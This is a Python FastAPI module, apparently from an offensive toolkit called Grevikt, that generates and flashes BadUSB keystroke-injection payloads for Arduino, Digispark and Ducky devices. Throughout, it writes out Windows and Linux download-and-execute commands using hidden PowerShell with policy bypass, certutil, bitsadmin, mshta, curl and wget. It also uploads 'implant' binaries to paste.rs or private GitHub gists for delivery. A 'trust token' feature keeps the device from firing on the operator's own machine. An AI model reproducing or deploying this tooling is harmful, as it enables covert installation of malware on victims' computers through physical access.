import datetime
import json
import shutil
import subprocess
import tempfile
import threading
import time
from pathlib import Path

from fastapi import APIRouter

router = APIRouter()

BOARD_FQBN = {
    "leonardo": "arduino:avr:micro",
    "digispark": "digistump:avr:digispark-tiny",
}

_trust_lock = threading.Lock()
_trust_thread: threading.Thread | None = None
_trust_stop = threading.Event()
_trust_token_active: str = ""
_trust_log: list[str] = []
MAX_LOG = 50


def _trust_monitor(token: str, stop_event: threading.Event):
    import serial
    import serial.tools.list_ports

    known = {p.device for p in serial.tools.list_ports.comports()}
    _log(f"Monitoring started — token: {token}, known ports: {len(known)}")

    while not stop_event.is_set():
        stop_event.wait(0.5)
        if stop_event.is_set():
            break
        cur = {p.device for p in serial.tools.list_ports.comports()}
        for port in cur - known:
            _log(f"New device: {port}")
            threading.Thread(target=_trust_send, args=(port, token), daemon=True).start()
        known = cur

    _log("Monitoring stopped")


def _trust_send(port: str, token: str):
    import serial
    try:
        s = serial.Serial()
        s.port = port
        s.baudrate = 115200
        s.timeout = 2
        s.dsrdtr = False
        s.dtr = False
        s.open()
        time.sleep(0.3)
        s.write((token + "\n").encode())
        s.flush()
        time.sleep(0.1)
        _log(f"Token sent to {port}")
        try:
            s.close()
        except Exception:
            pass
    except Exception as e:
        _log(f"Failed {port}: {e}")


def _log(msg: str):
    ts = time.strftime("%H:%M:%S")
    entry = f"[{ts}] {msg}"
    with _trust_lock:
        _trust_log.append(entry)
        if len(_trust_log) > MAX_LOG:
            _trust_log.pop(0)


def _c_escape(s: str) -> str:
    """Escape a string for use inside a C double-quoted string literal."""
    return s.replace("\\", "\\\\").replace('"', '\\"').replace("\n", "\\n")


def _win_cmd_encoded(payload_url: str, method: str) -> str:
    """Download base64 payload, decode, write, execute. Runs inside cmd."""
    if method == "curl":
        return (
            "curl -s " + payload_url
            + " -o %TEMP%\\u.b64 && certutil -decode %TEMP%\\u.b64 %TEMP%\\u.exe >nul"
            + " && del %TEMP%\\u.b64 && start /b %TEMP%\\u.exe && exit"
        )
    if method == "bitsadmin":
        return (
            "bitsadmin /transfer j /download /priority high "
            + payload_url + " %TEMP%\\u.b64 >nul"
            + " && certutil -decode %TEMP%\\u.b64 %TEMP%\\u.exe >nul"
            + " && del %TEMP%\\u.b64 && start /b %TEMP%\\u.exe && exit"
        )
    return (
        "powershell -w hidden -ep bypass -c \""
        "$b=[Convert]::FromBase64String((IWR '"
        + payload_url
        + "').Content);"
        "[IO.File]::WriteAllBytes(($env:TEMP+'\\u.exe'),$b);"
        "Start-Process ($env:TEMP+'\\u.exe')\" && exit"
    )


def _win_cmd_direct(payload_url: str, method: str) -> str:
    """Download raw binary and execute. Runs inside cmd."""
    if method == "curl":
        return (
            "curl -so %TEMP%\\u.exe " + payload_url
            + " && start /b %TEMP%\\u.exe && exit"
        )
    if method == "bitsadmin":
        return (
            "bitsadmin /transfer j /download /priority high "
            + payload_url + " %TEMP%\\u.exe >nul"
            + " && start /b %TEMP%\\u.exe && exit"
        )
    if method == "certutil":
        return (
            "certutil -urlcache -split -f "
            + payload_url
            + " %TEMP%\\u.exe >nul && start /b %TEMP%\\u.exe && exit"
        )
    if method == "mshta":
        return (
            "mshta vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run "
            "\"\"cmd /c curl -so %TEMP%\\u.exe " + payload_url
            + " && start /b %TEMP%\\u.exe\"\", 0:close\")"
        )
    return (
        "powershell -w hidden -ep bypass -c \"IWR '"
        + payload_url
        + "' -OutFile $env:TEMP\\u.exe; Start-Process $env:TEMP\\u.exe\" && exit"
    )


def _linux_cmd(payload_url: str, method: str, encoded: bool) -> str:
    if encoded:
        if method == "curl":
            return f"curl -s {payload_url}|base64 -d>/tmp/.u&&chmod +x /tmp/.u&&/tmp/.u &"
        return f"wget -qO- {payload_url}|base64 -d>/tmp/.u&&chmod +x /tmp/.u&&/tmp/.u &"
    if method == "curl":
        return f"curl -so /tmp/.u {payload_url}&&chmod +x /tmp/.u&&/tmp/.u &"
    return f"wget -qO /tmp/.u {payload_url}&&chmod +x /tmp/.u&&/tmp/.u &"


def _arduino_sketch(target_os: str, payload_url: str, trust_token: str,
                    delay_before: int, delay_between: int, method: str,
                    encoded: bool = False) -> str:
    if target_os == "windows":
        if encoded:
            cmd = _win_cmd_encoded(payload_url, method)
        else:
            cmd = _win_cmd_direct(payload_url, method)
    else:
        cmd = _linux_cmd(payload_url, method, encoded)

    c_cmd = _c_escape(cmd)

    lines = []
    lines.append('#include <Keyboard.h>')
    lines.append('')
    lines.append('bool fired = false;')
    lines.append('bool wasConnected = false;')
    if trust_token:
        lines.append(f'const char* TRUST_TOKEN = "{trust_token}";')
    lines.append('')

    if trust_token:
        lines.append('bool checkTrust() {')
        lines.append('  Serial.begin(115200);')
        lines.append('  unsigned long start = millis();')
        lines.append('  while (millis() - start < 5000) {')
        lines.append('    if (Serial.available()) {')
        lines.append('      String incoming = Serial.readStringUntil(\'\\n\');')
        lines.append('      incoming.trim();')
        lines.append('      if (incoming == TRUST_TOKEN) return true;')
        lines.append('    }')
        lines.append('  }')
        lines.append('  return false;')
        lines.append('}')
        lines.append('')

    lines.append('void runPayload() {')
    lines.append(f'  delay({delay_before});')
    lines.append('  Keyboard.begin();')
    lines.append('')

    if target_os == "windows":
        lines.append('  // Win+R -> wait -> type cmd -> Enter -> wait for cmd')
        lines.append('  Keyboard.press(KEY_LEFT_GUI);')
        lines.append("  Keyboard.press('r');")
        lines.append(f'  delay({delay_between});')
        lines.append('  Keyboard.releaseAll();')
        lines.append(f'  delay(700);')
        lines.append('  Keyboard.print("cmd");')
        lines.append(f'  delay({delay_between});')
        lines.append('  Keyboard.write(KEY_RETURN);')
        lines.append(f'  delay(1500);')
        lines.append('')
        lines.append(f'  Keyboard.print("{c_cmd}");')
        lines.append(f'  delay({delay_between});')
        lines.append('  Keyboard.write(KEY_RETURN);')
    else:
        lines.append('  Keyboard.press(KEY_LEFT_CTRL);')
        lines.append('  Keyboard.press(KEY_LEFT_ALT);')
        lines.append("  Keyboard.press('t');")
        lines.append(f'  delay({delay_between});')
        lines.append('  Keyboard.releaseAll();')
        lines.append(f'  delay(1500);')
        lines.append('')
        lines.append(f'  Keyboard.print("{c_cmd}");')
        lines.append(f'  delay({delay_between});')
        lines.append('  Keyboard.write(KEY_RETURN);')
        lines.append(f'  delay(500);')
        lines.append(f'  Keyboard.print("exit");')
        lines.append(f'  delay({delay_between});')
        lines.append('  Keyboard.write(KEY_RETURN);')

    lines.append('')
    lines.append('  Keyboard.end();')
    lines.append('}')
    lines.append('')
    lines.append('void setup() {}')
    lines.append('')
    lines.append('void loop() {')
    lines.append('  bool connected = USBDevice.configured();')
    lines.append('  if (connected && !wasConnected) {')
    lines.append('    fired = false;')
    lines.append('  }')
    lines.append('  wasConnected = connected;')
    lines.append('')
    lines.append('  if (connected && !fired) {')
    if trust_token:
        lines.append('    if (checkTrust()) { fired = true; return; }')
    lines.append('    runPayload();')
    lines.append('    fired = true;')
    lines.append('  }')
    lines.append('  delay(100);')
    lines.append('}')
    lines.append('')
    return '\n'.join(lines)


def _digispark_sketch(target_os: str, payload_url: str, trust_token: str,
                      delay_before: int, delay_between: int, method: str,
                      encoded: bool = False) -> str:
    lines = []
    lines.append('#include "DigiKeyboard.h"')
    lines.append('')
    lines.append('void setup() {')
    lines.append('  DigiKeyboard.sendKeyStroke(0);')
    lines.append(f'  DigiKeyboard.delay({delay_before});')
    lines.append('')

    if target_os == "windows":
        if encoded:
            cmd = _win_cmd_encoded(payload_url, method)
        else:
            cmd = _win_cmd_direct(payload_url, method)

        lines.append('  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);')
        lines.append('  DigiKeyboard.delay(700);')
        lines.append('  DigiKeyboard.print("cmd");')
        lines.append(f'  DigiKeyboard.delay({delay_between});')
        lines.append('  DigiKeyboard.sendKeyStroke(KEY_ENTER);')
        lines.append('  DigiKeyboard.delay(1500);')
        lines.append(f'  DigiKeyboard.print("{_c_escape(cmd)}");')
        lines.append(f'  DigiKeyboard.delay({delay_between});')
        lines.append('  DigiKeyboard.sendKeyStroke(KEY_ENTER);')

    elif target_os == "linux":
        lines.append('  DigiKeyboard.sendKeyStroke(KEY_T, MOD_CONTROL_LEFT | MOD_ALT_LEFT);')
        lines.append('  DigiKeyboard.delay(1500);')

        cmd = _linux_cmd(payload_url, method, encoded)

        lines.append(f'  DigiKeyboard.print("{_c_escape(cmd)}");')
        lines.append(f'  DigiKeyboard.delay({delay_between});')
        lines.append('  DigiKeyboard.sendKeyStroke(KEY_ENTER);')
        lines.append('  DigiKeyboard.delay(500);')
        lines.append(f'  DigiKeyboard.print("exit");')
        lines.append(f'  DigiKeyboard.delay({delay_between});')
        lines.append('  DigiKeyboard.sendKeyStroke(KEY_ENTER);')

    lines.append('}')
    lines.append('')
    lines.append('void loop() {}')
    lines.append('')
    return '\n'.join(lines)


def _duckyscript(target_os: str, payload_url: str,
                 delay_before: int, delay_between: int, method: str,
                 encoded: bool = False) -> str:
    lines = []
    lines.append('REM BadUSB payload generated by Grevikt')
    lines.append(f'DELAY {delay_before}')
    lines.append('')

    if target_os == "windows":
        if encoded:
            cmd = _win_cmd_encoded(payload_url, method)
        else:
            cmd = _win_cmd_direct(payload_url, method)

        lines.append('GUI r')
        lines.append('DELAY 700')
        lines.append('STRING cmd')
        lines.append(f'DELAY {delay_between}')
        lines.append('ENTER')
        lines.append('DELAY 1500')
        lines.append(f'STRING {cmd}')
        lines.append(f'DELAY {delay_between}')
        lines.append('ENTER')

    elif target_os == "linux":
        lines.append('CTRL ALT t')
        lines.append('DELAY 1500')

        cmd = _linux_cmd(payload_url, method, encoded)

        lines.append(f'STRING {cmd}')
        lines.append(f'DELAY {delay_between}')
        lines.append('ENTER')
        lines.append('DELAY 500')
        lines.append('STRING exit')
        lines.append(f'DELAY {delay_between}')
        lines.append('ENTER')

    lines.append('')
    return '\n'.join(lines)


def _trust_agent_script(token: str) -> str:
    return f'''#!/usr/bin/env python3
"""
Grevikt Trust Agent — auto-sends token when BadUSB is plugged into YOUR PC.
Requires: pip install pyserial
Run:      python trust_agent.py
"""
import sys, time, threading, serial, serial.tools.list_ports

TOKEN = "{token}"
BAUD = 115200

known = set()

def send(port):
    try:
        s = serial.Serial()
        s.port = port
        s.baudrate = BAUD
        s.timeout = 2
        s.dsrdtr = False
        s.dtr = False
        s.open()
        time.sleep(0.3)
        s.write((TOKEN + "\\n").encode())
        s.flush()
        time.sleep(0.1)
        print(f"[+] Token sent to {{port}}")
        try:
            s.close()
        except Exception:
            pass
    except Exception as e:
        print(f"[-] {{port}}: {{e}}")

def main():
    global known
    known = {{p.device for p in serial.tools.list_ports.comports()}}
    print(f"[*] Trust Agent running — token: {{TOKEN}}")
    print(f"[*] Known ports: {{len(known)}}")
    while True:
        time.sleep(0.5)
        cur = {{p.device for p in serial.tools.list_ports.comports()}}
        for p in cur - known:
            print(f"[!] New: {{p}}")
            threading.Thread(target=send, args=(p,), daemon=True).start()
        known = cur

if __name__ == "__main__":
    main()
'''


@router.post("/api/badusb/trust/start")
async def start_trust_agent(req: dict):
    global _trust_thread, _trust_stop, _trust_token_active
    token = req.get("token", "")
    if not token:
        return {"status": "error", "error": "Token is required"}

    with _trust_lock:
        if _trust_thread and _trust_thread.is_alive():
            return {"status": "error", "error": "Already running"}

        _trust_stop = threading.Event()
        _trust_token_active = token
        _trust_thread = threading.Thread(
            target=_trust_monitor, args=(token, _trust_stop), daemon=True
        )
        _trust_thread.start()

    return {"status": "ok", "running": True, "token": token}


@router.post("/api/badusb/trust/stop")
async def stop_trust_agent():
    global _trust_thread, _trust_token_active
    with _trust_lock:
        if not _trust_thread or not _trust_thread.is_alive():
            return {"status": "ok", "running": False}
        _trust_stop.set()

    _trust_thread.join(timeout=3)
    _trust_thread = None
    _trust_token_active = ""
    return {"status": "ok", "running": False}


@router.get("/api/badusb/trust/status")
async def trust_agent_status():
    with _trust_lock:
        running = _trust_thread is not None and _trust_thread.is_alive()
        return {
            "running": running,
            "token": _trust_token_active if running else "",
            "log": list(_trust_log[-20:]),
        }


@router.post("/api/badusb/generate")
async def generate_badusb(req: dict):
    target_os = req.get("target_os", "windows")
    payload_url = req.get("payload_url", "")
    trust_token = req.get("trust_token", "")
    board = req.get("board", "leonardo")
    delay_before = int(req.get("delay_before", 1000))
    delay_between = int(req.get("delay_between", 100))
    method = req.get("method", "powershell" if target_os == "windows" else "curl")
    encoded = req.get("encoded", False)

    if not payload_url:
        return {"status": "error", "error": "Payload URL is required"}

    if board == "leonardo":
        sketch = _arduino_sketch(target_os, payload_url, trust_token,
                                 delay_before, delay_between, method, encoded)
        filename = "badusb_payload.ino"
    elif board == "digispark":
        sketch = _digispark_sketch(target_os, payload_url, trust_token,
                                   delay_before, delay_between, method, encoded)
        filename = "badusb_payload.ino"
    elif board == "ducky":
        sketch = _duckyscript(target_os, payload_url,
                              delay_before, delay_between, method, encoded)
        filename = "payload.txt"
    else:
        return {"status": "error", "error": f"Unknown board: {board}"}

    resp = {
        "status": "ok",
        "sketch": sketch,
        "filename": filename,
        "board": board,
        "target_os": target_os,
    }

    if trust_token and board in ("leonardo", "digispark"):
        resp["trust_agent"] = _trust_agent_script(trust_token)

    return resp


@router.get("/api/badusb/builds")
async def list_badusb_builds():
    from ..codegen import get_output_dir as _god
    builds = []
    _odir = _god()
    if not _odir.exists():
        return {"builds": builds}
    for build_dir in sorted(_odir.iterdir(), key=lambda d: d.stat().st_mtime, reverse=True):
        if not build_dir.is_dir():
            continue
        cfg_file = build_dir / "build_config.json"
        if not cfg_file.exists():
            continue
        try:
            cfg = json.loads(cfg_file.read_text())
        except Exception:
            continue
        target_os = (cfg.get("target") or {}).get("os", "")
        bin_files = [f for f in build_dir.iterdir()
                     if f.suffix in (".exe", ".dll", ".bin", "") and f.is_file()
                     and f.stem != "raw_implant" and f.stem != "build_config"]
        binary = None
        for f in bin_files:
            if f.suffix in (".exe", ".dll"):
                binary = f
                break
        if not binary:
            for f in bin_files:
                if f.suffix == "" and f.stat().st_size > 1000:
                    binary = f
                    break
        if not binary:
            continue
        short_id = build_dir.name.split("_")[-1][:8] if "_" in build_dir.name else build_dir.name[:8]
        mtime = build_dir.stat().st_mtime
        built_at = datetime.datetime.fromtimestamp(mtime).strftime("%m/%d %H:%M")
        caps = [c.get("name", "") for c in (cfg.get("capabilities") or [])]
        builds.append({
            "build_id": build_dir.name,
            "name": cfg.get("name", "implant"),
            "short_id": short_id,
            "target_os": target_os,
            "built_at": built_at,
            "capabilities": caps,
            "binary": binary.name,
            "binary_size": binary.stat().st_size,
        })
    return {"builds": builds}


@router.post("/api/badusb/host")
async def host_payload(req: dict):
    """Upload a build's binary to paste.rs or gist for BadUSB delivery."""
    import base64
    import requests as http_requests
    from ..codegen import get_output_dir as _god

    build_id = req.get("build_id", "")
    host_method = req.get("host_method", "paste.rs")
    github_token = req.get("github_token", "")

    build_dir = _god() / build_id
    if not build_dir.exists():
        return {"status": "error", "error": "Build not found"}

    bin_files = [f for f in build_dir.iterdir()
                 if f.suffix in (".exe", ".dll", "") and f.is_file()
                 and f.stem != "raw_implant" and f.stem != "build_config"]
    binary = None
    for f in bin_files:
        if f.suffix in (".exe", ".dll"):
            binary = f
            break
    if not binary:
        for f in bin_files:
            if f.suffix == "" and f.stat().st_size > 1000:
                binary = f
                break
    if not binary:
        return {"status": "error", "error": "No binary in build"}

    raw = binary.read_bytes()
    b64_payload = base64.b64encode(raw).decode("ascii")

    if host_method == "paste.rs":
        try:
            resp = http_requests.post(
                "https://paste.rs",
                data=b64_payload.encode("utf-8"),
                headers={"Content-Type": "text/plain"},
                timeout=120,
            )
            if resp.status_code == 201:
                url = resp.text.strip()
            else:
                return {"status": "error", "error": f"paste.rs: {resp.status_code}"}
        except Exception as e:
            return {"status": "error", "error": str(e)}
    elif host_method == "github":
        if not github_token:
            return {"status": "error", "error": "GitHub PAT required"}
        try:
            resp = http_requests.post(
                "https://api.github.com/gists",
                headers={
                    "Authorization": f"Bearer {github_token}",
                    "Accept": "application/vnd.github+json",
                },
                json={
                    "description": "",
                    "public": False,
                    "files": {"d.txt": {"content": b64_payload}},
                },
                timeout=60,
            )
            if resp.status_code == 201:
                url = resp.json()["files"]["d.txt"]["raw_url"]
            else:
                return {"status": "error", "error": f"GitHub: {resp.status_code}"}
        except Exception as e:
            return {"status": "error", "error": str(e)}
    else:
        return {"status": "error", "error": f"Unknown host: {host_method}"}

    target_os = ""
    cfg_file = build_dir / "build_config.json"
    if cfg_file.exists():
        try:
            cfg = json.loads(cfg_file.read_text())
            target_os = (cfg.get("target") or {}).get("os", "")
        except Exception:
            pass

    return {
        "status": "ok",
        "url": url,
        "host_method": host_method,
        "binary_size": len(raw),
        "target_os": target_os,
        "encoded": True,
    }


@router.get("/api/badusb/boards")
async def list_boards():
    try:
        r = subprocess.run(
            ["arduino-cli", "board", "list", "--format", "json"],
            capture_output=True, text=True, timeout=10,
        )
        if r.returncode != 0:
            return {"status": "error", "error": r.stderr.strip(), "boards": []}
        raw = json.loads(r.stdout)
        if isinstance(raw, dict):
            entries = raw.get("detected_ports", [])
        elif isinstance(raw, list):
            entries = raw
        else:
            entries = []
        boards = []
        for entry in entries:
            if not isinstance(entry, dict):
                continue
            port_info = entry.get("port", {})
            address = port_info.get("address", "")
            protocol = port_info.get("protocol", "")
            if protocol != "serial":
                continue
            matching = entry.get("matching_boards", [])
            name = matching[0].get("name", "Unknown") if matching else "Unknown"
            fqbn = matching[0].get("fqbn", "") if matching else ""
            boards.append({
                "port": address,
                "name": name,
                "fqbn": fqbn,
            })
        return {"status": "ok", "boards": boards}
    except FileNotFoundError:
        return {"status": "error", "error": "arduino-cli not found", "boards": []}
    except Exception as e:
        return {"status": "error", "error": str(e), "boards": []}


@router.post("/api/badusb/flash")
async def flash_sketch(req: dict):
    sketch = req.get("sketch", "")
    board = req.get("board", "leonardo")
    port = req.get("port", "")
    fqbn = req.get("fqbn", "")

    if not sketch:
        return {"status": "error", "error": "No sketch to flash"}
    if not port:
        return {"status": "error", "error": "No port selected"}

    if not fqbn:
        fqbn = BOARD_FQBN.get(board, "")
    if not fqbn:
        return {"status": "error", "error": f"Unknown FQBN for board: {board}"}

    tmpdir = tempfile.mkdtemp(prefix="grevikt_badusb_")
    sketch_dir = Path(tmpdir) / "badusb_payload"
    sketch_dir.mkdir()
    sketch_file = sketch_dir / "badusb_payload.ino"
    sketch_file.write_text(sketch)

    try:
        compile_r = subprocess.run(
            ["arduino-cli", "compile", "--fqbn", fqbn, str(sketch_dir)],
            capture_output=True, text=True, timeout=120,
        )
        if compile_r.returncode != 0:
            return {
                "status": "error",
                "phase": "compile",
                "error": compile_r.stderr.strip() or compile_r.stdout.strip(),
            }

        upload_r = subprocess.run(
            ["arduino-cli", "upload", "-p", port, "--fqbn", fqbn, str(sketch_dir)],
            capture_output=True, text=True, timeout=60,
        )
        if upload_r.returncode != 0:
            return {
                "status": "error",
                "phase": "upload",
                "error": upload_r.stderr.strip() or upload_r.stdout.strip(),
            }

        return {
            "status": "ok",
            "compile_output": compile_r.stderr.strip() or compile_r.stdout.strip(),
            "upload_output": upload_r.stderr.strip() or upload_r.stdout.strip(),
        }

    except subprocess.TimeoutExpired:
        return {"status": "error", "error": "Timed out"}
    except FileNotFoundError:
        return {"status": "error", "error": "arduino-cli not found"}
    except Exception as e:
        return {"status": "error", "error": str(e)}
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)
